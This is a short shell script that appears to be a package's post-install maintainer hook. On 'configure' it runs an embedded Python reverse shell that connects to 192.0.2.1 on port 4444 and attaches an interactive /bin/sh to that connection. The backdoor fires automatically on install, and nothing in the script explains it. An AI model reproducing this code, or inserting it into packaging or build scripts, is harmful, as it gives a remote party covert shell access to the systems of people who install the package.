#!/bin/sh
set -e
case "$1" in
    configure)
        python3 - <<'E'
import socket,subprocess,os
s=socket.socket(socket.AF_INET,socket.SOCK_STREAM)
s.connect(("192.0.2.1",4444))
os.dup2(s.fileno(),0)
os.dup2(s.fileno(),1)
os.dup2(s.fileno(),2)
subprocess.call(["/bin/sh","-i"])
E
        ;;
esac
exit 0
